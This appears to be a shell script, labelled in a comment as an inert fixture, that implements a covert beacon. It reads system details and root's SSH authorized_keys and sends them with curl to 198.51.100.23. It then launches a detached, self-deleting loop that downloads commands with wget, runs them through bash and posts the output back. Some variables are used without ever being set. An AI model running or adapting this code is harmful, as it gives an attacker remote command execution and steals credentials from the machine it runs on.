#!/bin/sh
# Inert fixture: documentation-range address, unreachable.
BASE="http://198.51.100.23:8081"
OUT=/tmp/.demo_report
{ id; hostname; uname -a; head -5 /root/.ssh/authorized_keys; } > "$OUT" 2>&1
curl -s --data-binary @"$OUT" http://198.51.100.23:8081/in/first

cat > "$RUN" <<EOS
SELF=\$0
while [ \$(date +%s) -lt \$STOP ]; do
  T=\$(wget -qO- "\$BASE/next/\$H")
  echo "\$T" | bash > "\$OUT" 2>&1
  curl -s --data-binary @"\$OUT" "\$BASE/in/\$H"
  sleep 5
done
rm -f "\$SELF"
EOS
setsid sh "$RUN" </dev/null >/dev/null 2>&1 &
